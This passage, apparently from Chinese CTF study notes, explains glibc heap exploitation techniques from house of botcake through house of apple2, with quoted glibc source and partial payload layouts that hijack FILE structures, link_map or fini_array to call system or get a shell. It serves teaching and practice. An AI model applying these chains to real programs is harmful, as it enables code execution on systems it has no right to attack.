### 适用范围

- `2.23`—— 至今
- 可以分配任意大小的 `chunk`
- 程序在子线程执行malloc

### 利用原理

- 通过多线程或者特定的分配方式，创建一块非主arena的chunkA
- 然后通过chunkA的地址用

  ```cpp
  #define heap_for_ptr(ptr) \
    ((heap_info *) ((unsigned long) (ptr) & ~(HEAP_MAX_SIZE - 1)))
  ```

  该方式计算出`heap_for_ptr`的地址
- 在`heap_info_addr`处伪造mstate ar_ptr指针指向攻击者控制的伪造arena区域
- 之后修改chunkA的`non_main_arena`标志位为1
- 之后释放chunkA，此时arena_for_chunk(A)会通过伪造的`heap_info_addr->ar_ptr`找到伪造的arena区域
- 而伪造的arena区域 可以 控制 fastbin 链表头，实现**任意地址分配**，以此实现任意地址写

### 相关技巧

- 一般来说，可以分配任意大小的 `chunk`，还能堆溢出，很多技巧都能用
- 这个技巧是希望大家关注对于 `arena` 的攻击
- 甚至可以直接修改 `thread_arena` 这个变量

### 利用效果

- 任意地址写任意值

## house of botcake

### 漏洞成因

`double free`

### 适用范围

- `2.26`—— 至今
- 多次释放 `chunk` 的能力

### 利用原理

该技巧可以用于绕过 `tcache->key` 的检查，利用过程如下：

- 申请7个大于size大于0x80的chunk，然后再申请3个，分别为chunkA，chunkB，chunkC（chunkC只是用来隔断`top chunk`）
- 释放前7个chunk进入tcache，之后释放chunkB进入unsortedbin，然后释放chunkA与chunkB合并
- 之后从tcache中分配一个chunk
- 然后再次释放chunkB，使得chunkB进入tcache，此时chunkB就既位于unsortedbin也位于tcache中
- 之后再次申请一个chunk，就得到了chunkB，但是此时的chunkB还位于unsortedbin

### 相关技巧

- 在高版本需要绕过指针保护的检查

### 利用效果

- 构造出**堆重叠**，为后续利用做准备

## house of rust

### 漏洞成因

堆溢出

### 适用范围

- `2.26`——至今
- 可以进行`tcache stash unlinking`攻击
- 可以进行`largebin attack`
- 不需要泄露地址

### 利用原理

**前置知识**

首先需要知道`tcachebin stash unlinking`，下面称之为`TSU`技巧：

- `tcachebin[A]`为空
- `smallbin[A]`有`8`个
- 修改第`8`个`smallbin chunk`的`bk`为`addr`
- 分配`malloc(A)`的时候，`addr+0x10`会被写一个`libc`地址

还要知道`tcachebin stash unlinking+`，下面称之为`TSU+`技巧：

- `tcachebin[A]`为空
- `smallbin[A]`有`8`个
- 修改第`7`个`smallbin chunk`的`bk`为`addr`，还要保证`*(addr+0x18)`是一个合法可写的地址
- 分配`malloc(A)`的时候，`addr`会被链入到`tcachebin`，也就是可以分配到`addr`处

**第一阶段：堆风水布局（Heap Feng Shui）**

- 首先先分配14个0x90的chunk(编号1-14)，然后再接替释放到tcache和smallbin中（1\3\5\7\9\11\13释放到tcahce….）
- 之后通过分配大chunk将unsortedbin中的都放入smallbin

**第二阶段：Tcache Stashing Unlink+ 结合 Largebin 攻击**

- 然后通过WAF修改chunk14的size片段为0xB0，之后再次释放chunk14到tcahce[0xB0]中，此时他的bk就是tcahce_key，也就是`&tcahce_perthread_struct+0x10`，但是同时也造成了smallbin链的破坏
- 再次修改chunk14的bk的最低字节为0x80，指向`tcache_perthread_struct + 0x80 - 0x18`（0x30 tcache头部附近）
- 之后通过largebin attack修改chunk14的fd以修复smallbin链
- 清空tcahe然后再次分配0x90块，触发Tcache Stashing Unlink+机制，使得0x90 tcache头部指向`tcache_perthread_struct + 0x80`

**第三阶段：Tcache Stashing Unlink 结合二次Largebin攻击**

- 分配15个0xa0的块
- 通过将`Tcache Stashing Unlink`将libc地址写入`tcache_perthread_struct`

**第四阶段：stdout FSOP泄露libc**

- 利用第三阶段写入的libc地址，部分写，多次爆破，即可将chunk分配到`_IO_2_1_stdout_`结构
- 之后通过结构体复写即可触发libc泄露，泄露完就简单多了

```python
_flags = 0xfbad1800
payload=p64(_flags)+p64(0)*3
```

**第五阶段：最终Shell获取**

- `__free_hook`写system或者onegadget都是可以的

上面的过程最好的情况下需要爆破`1/16`，最差`1/256`。

**但是**，`2.34`之后，`tcache_key`是一个随机数，不是`tcache_perthread_struct + 0x10`了。

所以，此时可以加上`largebin attack`，把以上的第二步变为：继续用`largebin attack`向其`bk`写一个堆地址，然后还要部分写`bk`使其落在`tcache_perthread_struct`区域。其他步骤一样。

或者，在`smallbin`里面放`9`个，这样第`8`个的`bk`肯定就是一个堆地址。此时就需要爆破`1/16`的堆，`1/16`的`glibc`地址，成功的概率是`1/256`。

### 相关技巧

- 总的来说，就是利用`tcachebin stash unlinking`打`tcache_perthread_struct`
- 利用`largebin attack`构造合法地址

### 利用效果

- 任意地址分配
- 任意函数执行

## house of crust

### 漏洞成因

堆溢出

### 适用范围

- `2.26`——`2.37`
- 可以进行`tcache stash unlinking`攻击
- 可以进行`largebin attack`
- 不需要泄露地址

### 利用原理

其他步骤和上面的`house of rust`一样，但是到第五步的时候，去修改`global_max_fast`

后面的步骤和`house of corrosion`是一样的，通过写原语打`stderr`修改`one_gadget`拿到`shell`。

### 相关技巧

- `house of crust = house of corrosion + house of rust`
- `2.37`之后，`house of corrosion`使用受限

## house of io

### 漏洞成因

堆溢出

### 适用范围

- `2.26`—— 至今

### 利用原理

其他博客上对该方法的介绍如下：

```
The tcache_perthread_object is allocated when the heap is created. Furthermore, it is stored right at the heap's beginning (at a relatively low memory address). The safe-linking mitigation aims to protect the fd/next pointer within the free lists. However, the head of each free-list is not protected. Additionally, freeing a chunk and placing it into the tcachebin also places a non-protected pointer to the appropriate tcache entry in the 2nd qword of a chunks' user data. The House of IO assumes one of three scenarios for the bypass to work. First, any attacker with a controlled linear buffer underflow over a heap buffer, or a relative arbitrary write will be able to corrupt the tcache. Secondly, a UAF bug allowing to read from a freed tcache eligible chunk leaks the tcache and with that, the heap base. Thirdly, a badly ordered set of calls to free(), ultimately passing the address of the tcache itself to free, would link the tcache into the 0x290 sized tcachebin. Allocating it as a new chunk would mean complete control over the tcache's values.
```

可以看出来，其实就是对 `tcache_perthread_struct` 结构体的攻击，想办法将其释放掉，然后再申请回来，申请回来的时候就能控制整个 `tcache` 的分配。

### 相关技巧

- 围绕 `tcache_perthread_struct` 进行攻击

### 利用效果

- 任意地址分配

## house of banana

### 漏洞成因

堆溢出

### 适用范围

- `2.23`—— 至今
- 可以进行 `largebin attack`
- 能执行 `exit` 函数

### 利用原理

```cpp
for (i = 0; i < nmaps; ++i)
{
    struct link_map *l = maps[i];

    if (l->l_init_called)
    {
        /* Make sure nothing happens if we are called twice.  */
        l->l_init_called = 0;

        /* Is there a destructor function?  */
        if (l->l_info[DT_FINI_ARRAY] != NULL
            || (ELF_INITFINI && l->l_info[DT_FINI] != NULL))
        {
            /* When debugging print a message first.  */
            if (__builtin_expect (GLRO(dl_debug_mask)
                                  & DL_DEBUG_IMPCALLS, 0))
                _dl_debug_printf ("\ncalling fini: %s [%lu]\n\n",
                                  DSO_FILENAME (l->l_name),
                                  ns);

            /* First see whether an array is given.  */
            if (l->l_info[DT_FINI_ARRAY] != NULL)
            {
                ElfW(Addr) *array =
                    (ElfW(Addr) *) (l->l_addr
                                    + l->l_info[DT_FINI_ARRAY]->d_un.d_ptr);
                unsigned int i = (l->l_info[DT_FINI_ARRAYSZ]->d_un.d_val
                                  / sizeof (ElfW(Addr)));
                while (i-- > 0)
                    ((fini_t) array[i]) ();  //调用函数
            }

            /* Next try the old-style destructor.  */
            if (ELF_INITFINI && l->l_info[DT_FINI] != NULL)
                DL_CALL_DT_FINI
                (l, l->l_addr + l->l_info[DT_FINI]->d_un.d_ptr);
        }

        #ifdef SHARED
        /* Auditing checkpoint: another object closed.  */
        _dl_audit_objclose (l);
        #endif
    }

    /* Correct the previous increment.  */
    --l->l_direct_opencount;
}
```

```cpp
ElfW(Addr) *array =
    (ElfW(Addr) *) (l->l_addr
                    + l->l_info[DT_FINI_ARRAY]->d_un.d_ptr);//DT_FINI_ARRAY=26 d_un.d_ptr偏移为8
```

也就是我们将`l->l_info[26]`写入`l_info[26]`的地址，`array`的值就是`l_info[27]`中存放的值

```cpp
unsigned int i = (l->l_info[DT_FINI_ARRAYSZ]->d_un.d_val
                  / sizeof (ElfW(Addr))); //DT_FINI_ARRAYSZ=28，还是偏移8
```

也就是说我们在`l_info[28]`写入`l_info[28]`的地址，`i`的值就是`l_info[29]中存放的值/8`

```cpp
while (i-- > 0)
    ((fini_t) array[i]) ();  //调用函数
```

最后会执行`array[i]->array[0]`，从i到0调用

**2.31打orw：**

- 通过largebin attack伪造`_rtld_global`的`link_map`地址
- 然后布局link_map打orw

  ```python
  link_map=p64(0)
  link_map+=p64(libc_base+0x223740)#l_next
  link_map+=p64(0)
  link_map+=p64(heap_base+0xb90+0x40)#l_real
  link_map+=p64(0)*28
  link_map+=p64(heap_base+0xc08+0x98+0x40)#l->l_info[26]
  link_map+=p64(heap_base+0xc08+32+0x98+0x40)#l->l_info[26]->d_un.d_ptr
  link_map+=p64(heap_base+0xc08+0x10+0x98+0x40)#l->l_info[28]
  link_map+=p64(0x20)#//i=l->l_info[28]->d_un.d_val
  link_map+=b"flag\x00\x00\x00\x00"
  link_map+=p64(heap_base+0xb90+0x40)
  link_map+=p64(setcontext)
  link_map+=p64(ret_addr)
  link_map+=p64(0)*12
  link_map+=p64(0)#rdi
  link_map+=p64(heap_base+0xdc8)#rsi
  link_map+=p64(0)*2
  link_map+=p64(0x100)#rdx
  link_map+=p64(0)*2
  ```

**2.27打onegadget：**

- link_map：

  ```cpp
  link_map=p64(0)*1
  link_map+=p64(libc_base+0x61c710)#l_next
  link_map+=p64(0)
  link_map+=p64(heap_base+0xb90)#l_real
  link_map+=p64(0)*28
  link_map+=p64(heap_base+0xc08+0x98)#l->l_info[26]
  link_map+=p64(heap_base+0xc08+32+0x98)#l->l_info[26]->d_un.d_ptr
  link_map+=p64(heap_base+0xc08+0x10+0x98)#l->l_info[28]
  link_map+=p64(8)#//i=l->l_info[28]->d_un.d_val
  link_map+=p64(one_gadget)
  link_map+=p64(heap_base+0xb90)
  link_map+=p64(0)*58
  link_map+=p64(0x800000000)
  ```

### 相关技巧

- 伪造 `fini_array` 数组的时候，是从后往前遍历的
- 有时候远程的 `rtld_global` 的偏移与本地不一样，需要爆破
- 如果不想逐个伪造，可以直接用 `gdb` 从内存里面 `dump` 出来，然后基于偏移修改内存即可

### 利用效果

- 任意代码执行

## house of kiwi

### 漏洞成因

堆溢出

### 适用范围

- `2.23`——`2.36`
- 在 `malloc` 流程中触发 `assert`

### 利用原理

主要是提供了一种在程序中调用 `IO` 流函数的思路：

```cpp
#if IS_IN (libc)
#ifndef NDEBUG
# define __assert_fail(assertion, file, line, function)			\
	 __malloc_assert(assertion, file, line, function)

extern const char *__progname;

static void
__malloc_assert (const char *assertion, const char *file, unsigned int line,
		 const char *function)
{
  (void) __fxprintf (NULL, "%s%s%s:%u: %s%sAssertion `%s' failed.\n",
		     __progname, __progname[0] ? ": " : "",
		     file, line,
		     function ? function : "", function ? ": " : "",
		     assertion);
  fflush (stderr);
  abort ();
}
#endif
#endif
```

可以看到，调用到了 `fxprintf` 和 `fflush(stderr)`。对stderr进行劫持

在`_int_malloc`中

```cpp
assert ((old_top == initial_top (av) && old_size == 0) ||
        ((unsigned long) (old_size) >= MINSIZE &&
         prev_inuse (old_top) &&
         ((unsigned long) old_end & (pagesize - 1)) == 0));
```

这个对top进行了assert判断

```cpp
old_size >= 0x20;
old_top.prev_inuse = 0;
old_top页对齐
```

因此只要堆溢出改个size就可以触发assert了

在`__fxprintf`函数中调用的是偏移0x38的指针

在`fflush`函数中调用到了一个指针:位于`_IO_file_jumps`中的`_IO_file_sync`指针,且观察发现RDX寄存器的值为`IO_helper_jumps`指针

因此有以下的利用：

- 通过largebin attack劫持stderr指针
- 通过堆溢出或其他手法触发assert
- 修改 `_IO_file_jumps + 0x60`的`_IO_file_sync`指针为`setcontext+61`
- 修改`IO_helper_jumps + 0xA0 and 0xA8`分别为可迁移的存放有ROP的位置和ret指令的gadget位置,则可以进行栈迁移(感觉条件要求好多，但是对于assert触发的IO可以利用)

### 利用效果

- 触发 `IO` 处理流程，为后续利用做准备

## house of emma

### 漏洞成因

堆溢出

### 适用范围

- `2.23`—— 至今
- 可以进行两次 `largebin attack`
- 或者可以进行两次任意地址写堆地址
- 可以触发 `IO` 流操作

### 利用原理

在vtable的合法范围之内，存在`_IO_cookie_jumps`，可以通过偏移来调用vtable表里的所有函数

```cpp
static const struct _IO_jump_t _IO_cookie_jumps libio_vtable = {
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_file_finish),
  JUMP_INIT(overflow, _IO_file_overflow),
  JUMP_INIT(underflow, _IO_file_underflow),
  JUMP_INIT(uflow, _IO_default_uflow),
  JUMP_INIT(pbackfail, _IO_default_pbackfail),
  JUMP_INIT(xsputn, _IO_file_xsputn),
  JUMP_INIT(xsgetn, _IO_default_xsgetn),
  JUMP_INIT(seekoff, _IO_cookie_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_file_setbuf),
  JUMP_INIT(sync, _IO_file_sync),
  JUMP_INIT(doallocate, _IO_file_doallocate),
  JUMP_INIT(read, _IO_cookie_read),
  JUMP_INIT(write, _IO_cookie_write),
  JUMP_INIT(seek, _IO_cookie_seek),
  JUMP_INIT(close, _IO_cookie_close),
  JUMP_INIT(stat, _IO_default_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue),
};
```

```cpp
static ssize_t
_IO_cookie_read (FILE *fp, void *buf, ssize_t size)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_read_function_t *read_cb = cfile->__io_functions.read;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (read_cb);
#endif

  if (read_cb == NULL)
    return -1;

  return read_cb (cfile->__cookie, buf, size);
}

static ssize_t
_IO_cookie_write (FILE *fp, const void *buf, ssize_t size)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_write_function_t *write_cb = cfile->__io_functions.write; //0xf0
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (write_cb);
#endif

  if (write_cb == NULL)
    {
      fp->_flags |= _IO_ERR_SEEN;
      return 0;
    }

  ssize_t n = write_cb (cfile->__cookie, buf, size);
  if (n < size)
    fp->_flags |= _IO_ERR_SEEN;

  return n;
}

static off64_t
_IO_cookie_seek (FILE *fp, off64_t offset, int dir)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_seek_function_t *seek_cb = cfile->__io_functions.seek;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (seek_cb);
#endif

  return ((seek_cb == NULL
	   || (seek_cb (cfile->__cookie, &offset, dir)
	       == -1)
	   || offset == (off64_t) -1)
	  ? _IO_pos_BAD : offset);
}

static int
_IO_cookie_close (FILE *fp)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_close_function_t *close_cb = cfile->__io_functions.close;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (close_cb);
#endif

  if (close_cb == NULL)
    return 0;

  return close_cb (cfile->__cookie);
}
```

这四个函数作为我们考虑范围内的函数，发现其中调用的函数都是`_IO_cookie_file`的一个成员

```cpp
/* Special file type for fopencookie function.  */
struct _IO_cookie_file
{
  struct _IO_FILE_plus __fp;
  void *__cookie;
  cookie_io_functions_t __io_functions;
};

typedef struct _IO_cookie_io_functions_t
{
  cookie_read_function_t *read;		/* Read bytes.  */
  cookie_write_function_t *write;	/* Write bytes.  */
  cookie_seek_function_t *seek;		/* Seek/tell file position.  */
  cookie_close_function_t *close;	/* Close file.  */
} cookie_io_functions_t;
```

但是我们发现

```cpp
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (seek_cb);
#endif
```

在Glibc2.34及以上版本中的函数都进行了指针加密

```cpp
0x7ffff7e06774 <_IO_cookie_write+20>:        ror    rax,0x11
0x7ffff7e06778 <_IO_cookie_write+24>:        xor    rax,QWORD PTR fs:0x30
```

显示右移0x11位，然后和tls里的一个数据进行了异或，因此我们只需要通过TSU，largebin attack等的手法将其改为一个特定的值，就能进行绕过，反正要么泄露要么覆盖，只要能成就行

因此，利用思路如下：

- 截至某个 `IO_FILE` 的指针（`IO_list_all/stdxxx->chain` 等都可以）为堆地址
- 堆上伪造 `IO_FILE` 结构，其 `vtable` 替换为`_IO_cookie_jumps+XX`，`XX` 为一个偏移量
- 伪造好函数指针和调用参数，指针需要循环异或和加密（在执行`_IO_cookie_write`的时候，rdi是fake_iofile，因此可以通过gadget来ROP）
- 调用到`_IO_cookie_read` 等函数，进而执行任意函数

### 相关技巧

- 常用的 `gadget` 有：

  ```cpp
  ;栈迁移
  mov    rbp,QWORD PTR [rdi+0x48]
  mov    rax,QWORD PTR [rbp+0x18]
  lea    r13,[rbp+0x10]
  mov    DWORD PTR [rbp+0x10],0x0
  mov    rdi,r13
  call   QWORD PTR [rax+0x28]

  ; rdi转rdx
  mov rdx, qword ptr [rdi + 8]
  mov qword ptr [rsp], rax
  call qword ptr [rdx + 0x20]
  ```
- `pointer_guard` 就在 `canary` 下面，偏移可能需要爆破

### 利用效果

- 任意函数执行

### 例题

2021 湖湘杯的 House OF Emma

## house of pig

### 漏洞成因

堆溢出

### 适用范围

- `2.23`—— 至今
- 可以进行 `largebin attack`
- 可以触发 `IO` 流操作

### 利用原理

在`_IO_str_jumps` 中，存在着`_IO_str_overflow` 函数：

```cpp
int
_IO_str_overflow (FILE *fp, int c)
{
  int flush_only = c == EOF;
  size_t pos;
  if (fp->_flags & _IO_NO_WRITES)
      return flush_only ? 0 : EOF;
  if ((fp->_flags & _IO_TIED_PUT_GET) && !(fp->_flags & _IO_CURRENTLY_PUTTING))
    {
      fp->_flags |= _IO_CURRENTLY_PUTTING;
      fp->_IO_write_ptr = fp->_IO_read_ptr;
      fp->_IO_read_ptr = fp->_IO_read_end;
    }
  pos = fp->_IO_write_ptr - fp->_IO_write_base;
  if (pos >= (size_t) (_IO_blen (fp) + flush_only))
    {
      if (fp->_flags & _IO_USER_BUF) /* not allowed to enlarge */
	return EOF;
      else
	{
	  char *new_buf;
	  char *old_buf = fp->_IO_buf_base; // 覆盖到这里
	  size_t old_blen = _IO_blen (fp);
	  size_t new_size = 2 * old_blen + 100;
	  if (new_size < old_blen)
	    return EOF;
	  new_buf = malloc (new_size); // 调用malloc
	  if (new_buf == NULL)
	    {
	      /*	  __ferror(fp) = 1; */
	      return EOF;
	    }
	  if (old_buf)
	    {
	      memcpy (new_buf, old_buf, old_blen);// 调用memecpy，覆盖
	      free (old_buf); // 调用free
	      /* Make sure _IO_setb won't try to delete _IO_buf_base. */
	      fp->_IO_buf_base = NULL;
	    }
	  memset (new_buf + old_blen, '\0', new_size - old_blen);
      //......
      }
  }
```

```cpp
#define _IO_blen(fp) ((fp)->_IO_buf_end - (fp)->_IO_buf_base)
```

只需要合理控制`_IO_buf_end`和`_IO_buf_base`就可以实现chunk的size可控，只要分配出来的chunk也可控，那么就可以在任意地址任意写

利用流程如下：

- 先通过largebin attack将想控制的chunk_addr+0x18写上一个堆地址，然后通过tcache stashing unlink+使得分配的chunk可控
- 伪造一个`_IO_FILE_plus`结构，其vtable指向`_IO_str_jumps`
- 然后伪造的`_IO_buf_base`为想写入的值的起点（所以要先在已知地址写入想写入的数据），之后合理控制`_IO_buf_end`实现控制分配chunk的大小
- 在 `memcpy` 中覆盖地址，如可以覆盖`__malloc_hook/__free_hook` 等

该方法需要结合其他堆利用技术，需要保证 `malloc` 分配出来的 `chunk` 的地址是可控的。该方法主要提供了对 `IO` 系列函数中间接调用 `mallc/free/memcpy` 的组合利用。

### 相关技巧

- 可以 `largebin attack` 打掉 `mp_.tcachebins`，进而能把很大的 `chunk` 也放进入 `tcache` 进行管理
- 高版本没有 `hook` 的话，可以利用 `memcpy@got`，通过覆写 `got` 来进行 `rce`
- 可以多次 `house of pig` 组合调用

### 利用效果

- 任意函数执行
- `ROP` 控制程序执行流

## house of obstack

### 漏洞成因

堆溢出

### 适用范围

- `2.23`—— 至今
- 可以执行一次 `largebin attack`
- 可以触发 `IO` 流操作

### 利用原理

一条新的利用链，伪造 `vtable` 为`_IO_obstack_jumps`，然后调用到`_IO_obstack_xsputn`，紧接着调用 `obstack_grow`，其代码为：

```cpp
#define obstack_grow(OBSTACK, where, length)                      \
  __extension__                                   \
    ({ struct obstack *__o = (OBSTACK);                       \
       int __len = (length);                              \
       if (_o->next_free + __len > __o->chunk_limit)                  \
     _obstack_newchunk (__o, __len);                      \
       memcpy (__o->next_free, where, __len);                     \
       __o->next_free += __len;                           \
       (void) 0; })
```

然后在`_obstack_newchunk` 调用了 `CALL_CHUNKFUN` 这个宏

```cpp
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
  [...]
}
```

这个宏会调用到函数指针：

```cpp
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
  [...]
}
```

因此，其就是利用该函数指针进行控制程序的执行流。

### 相关技巧

伪造的 `IO_FILE` 布局如下：

- 利用 `largebin attack` 伪造`_IO_FILE`，记完成伪造的 `chunk` 为 `A`（或者别的手法）
- `chunk A` 内偏移为 `0xd8` 处设为`_IO_obstack_jumps+0x20`
- `chunk A` 内偏移为 `0xe0` 处设置 `chunk A` 的地址作为 `obstack` 结构体
- `chunk A` 内偏移为 `0x18` 处设为 `1`（`next_free`)
- `chunk A` 内偏移为 `0x20` 处设为 `0`（`chunk_limit`）
- `chunk A` 内偏移为 `0x48` 处设为 `&/bin/sh`
- `chunk A` 内偏移为 `0x38` 处设为 `system` 函数的地址
- `chunk A` 内偏移为 `0x28` 处设为 `1`（`_IO_write_ptr`)
- `chunk A` 内偏移为 `0x30` 处设为 `0` (`_IO_write_end`)
- `chunk A` 内偏移为 `0x50` 处设为 `1` (`use_extra_arg`)

```cpp
payload=flat(
    {
        0x18:1,
        0x20:0,
        0x28:1,
        0x30:0,
        0x38:&system,
        0x48:&/bin/sh,
        0x50:1,
        0xd8:&_IO_obstack_jumps+0x20,
        0xe0:chunkA,
    }
    filler= '\x00'
)
```

`glibc-2.37` 开始这个方法的调用链为：`__printf_buffer_as_file_overflow -> __printf_buffer_flush -> __printf_buffer_flush_obstack->__obstack_newchunk`。

### 利用效果

- 任意函数执行

## house of apple2

### 漏洞成因

- 堆溢出

### 适用范围

- `2.23`—— 至今
- 已知 `heap` 地址和 `glibc` 地址
- 能控制程序执行 `IO` 操作，包括但不限于：从 `main` 函数返回、调用 `exit` 函数、通过`__malloc_assert` 触发
- 能控制`_IO_FILE` 的 `vtable` 和`_wide_data`，一般使用 `largebin attack` 去控制

### 利用原理

在`_IO_wfile_jumps`的`_IO_wfile_overflow` 函数中

```cpp
wint_t
_IO_wfile_overflow (FILE *f, wint_t wch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0)
    {
      /* Allocate a buffer if needed. */
      if (f->_wide_data->_IO_write_base == 0)
	{
	  _IO_wdoallocbuf (f);
	  _IO_free_wbackup_area (f);
	  _IO_wsetg (f, f->_wide_data->_IO_buf_base,
		     f->_wide_data->_IO_buf_base, f->_wide_data->_IO_buf_base);
......
    }
......
}
```

调用`_IO_wdoallocbuf (f);`

```cpp
void
_IO_wdoallocbuf (FILE *fp)
{
  if (fp->_wide_data->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED))
    if ((wint_t)_IO_WDOALLOCATE (fp) != WEOF)
      return;
  _IO_wsetb (fp, fp->_wide_data->_shortbuf,
		     fp->_wide_data->_shortbuf + 1, 0);
}
libc_hidden_def (_IO_wdoallocbuf)
```

调用了`(wint_t)_IO_WDOALLOCATE (fp)`这个函数

```cpp
#define _IO_WDOALLOCATE(FP) WJUMP0 (__doallocate, FP)
#define WJUMP0(FUNC, THIS) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)

#define _IO_WIDE_JUMPS(THIS) \
  _IO_CAST_FIELD_ACCESS ((THIS), struct _IO_FILE, _wide_data)->_wide_vtable
```

可以看到调用的是`_wide_vtable`里的`__doallocate`函数

```cpp
struct _IO_FILE_plus
file = {
    _flags = -72537977,
    _IO_read_ptr = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_read_end = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_read_base = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_write_base = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_write_ptr = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_write_end = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_buf_base = 0x7f6d399137e3 <_IO_2_1_stdout_+131> "\n",
    _IO_buf_end = 0x7f6d399137e4 <_IO_2_1_stdout_+132> "",
    _IO_save_base = 0x0,
    _IO_backup_base = 0x0,
    _IO_save_end = 0x0,
    _markers = 0x0,
    _chain = 0x7f6d39912a80 <_IO_2_1_stdin_>,
    _fileno = 1,
    _flags2 = 0,
    _old_offset = -1,
    _cur_column = 0,
    _vtable_offset = 0 '\000',
    _shortbuf = "\n",
    _lock = 0x7f6d39915730 <_IO_stdfile_1_lock>,
    _offset = -1,
    _codecvt = 0x0,
    _wide_data = 0x7f6d39912980 <_IO_wide_data_1>,
    _freeres_list = 0x0,
    _freeres_buf = 0x0,
    __pad5 = 0,
    _mode = -1,
    _unused2 = '\000' <repeats 19 times>
  },
  vtable = 0x7f6d39914560 <__GI__IO_file_jumps>
```

有一个`_wide_data`结构体，之前分析调用的是`_wide_data`的`wide_vtable`里的函数

```cpp
struct _IO_wide_data
 _IO_read_ptr = 0x0,
 _IO_read_end = 0x0,
 _IO_read_base = 0x0,
 _IO_write_base = 0x0,
 _IO_write_ptr = 0x0,
 _IO_write_end = 0x0,
 _IO_buf_base = 0x0,
 _IO_buf_end = 0x0,
 _IO_save_base = 0x0,
 _IO_backup_base = 0x0,
 _IO_save_end = 0x0,
 _IO_state = {
   __count = 0,
   __value = {
     __wch = 0,
     __wchb = "\000\000\000"
   }
 },
 _IO_last_state = {
   __count = 0,
   __value = {
     __wch = 0,
     __wchb = "\000\000\000"
   }
 },
 _codecvt = {
   __cd_in = {
     step = 0x0,
     step_data = {
       __outbuf = 0x0,
       __outbufend = 0x0,
       __flags = 0,
       __invocation_counter = 0,
       __internal_use = 0,
       __statep = 0x0,
       __state = {
         __count = 0,
         __value = {
           __wch = 0,
           __wchb = "\000\000\000"
         }
       }
     }
   },
   __cd_out = {
     step = 0x0,
     step_data = {
       __outbuf = 0x0,
       __outbufend = 0x0,
       __flags = 0,
       __invocation_counter = 0,
       __internal_use = 0,
       __statep = 0x0,
       __state = {
         __count = 0,
         __value = {
           __wch = 0,
           __wchb = "\000\000\000"
         }
       }
     }
   }
 },
 _shortbuf = L"",
 _wide_vtable = 0x7f6d39914020 <__GI__IO_wfile_jumps>
```

因此有以下利用：

- 将 `IO_FILE` 中的 `vtable` 字段改为 `_IO_wfile_jumps`
- 将 `IO_FILE` 中的 `wide_data` 设置为可控堆地址，目的是控制 `wide_data` 中的 `write_base` 和 `buf_base` 为0
- 控制 `wide_data->wide_vtable` 为地址 `A`，地址 `A` 满足 `*(A+0x68) == system` （此处的 `system` 地址是自己布置的）

总结下执行到最后的位置**需要绕过的检查**

1. `_flags` 设置为`~(2 | 0x8 | 0x800)` ，如果是需要获取 `shell` 的话，那么可以将参数写为 `sh;` 这样 `_flags` 既能绕过检查，又能被 `system` 函数当做参数成功执行。需要注意的是 `sh;` 前面是有两个空格的（这个值是 `0x3b68732020` ）
2. `_wide_data->_IO_write_base` 设置为 `0` , `fp->_wide_data->_IO_buf_base` 设置为 `0`
3. `fp->_mode == 0` 和 `fp->_IO_write_ptr > fp->_IO_write_base` ,这样即可触发 `_IO_OVERFLOW`。

### 相关技巧

利用`_IO_wfile_overflow` 函数控制程序执行流时对 `fp` 的设置如下：

- `_flags` 设置为 `~(2 | 0x8 | 0x800)`，如果不需要控制 `rdi`，设置为 `0` 即可；如果需要获得 `shell`，可设置为 `sh;`，注意前面有两个空格
- `vtable` 设置为`_IO_wfile_jumps/_IO_wfile_jumps_mmap/_IO_wfile_jumps_maybe_mmap` 地址（加减偏移），使其能成功调用`_IO_wfile_overflow` 即可
- `_wide_data` 设置为可控堆地址 `A`，即满足 `*(fp + 0xa0) = A`
- `_wide_data->_IO_write_base` 设置为 `0`，即满足 `*(A + 0x18) = 0`
- `_wide_data->_IO_buf_base` 设置为 `0`，即满足 `*(A + 0x30) = 0`
- `_wide_data->_wide_vtable` 设置为可控堆地址 `B`，即满足 `*(A + 0xe0) = B`
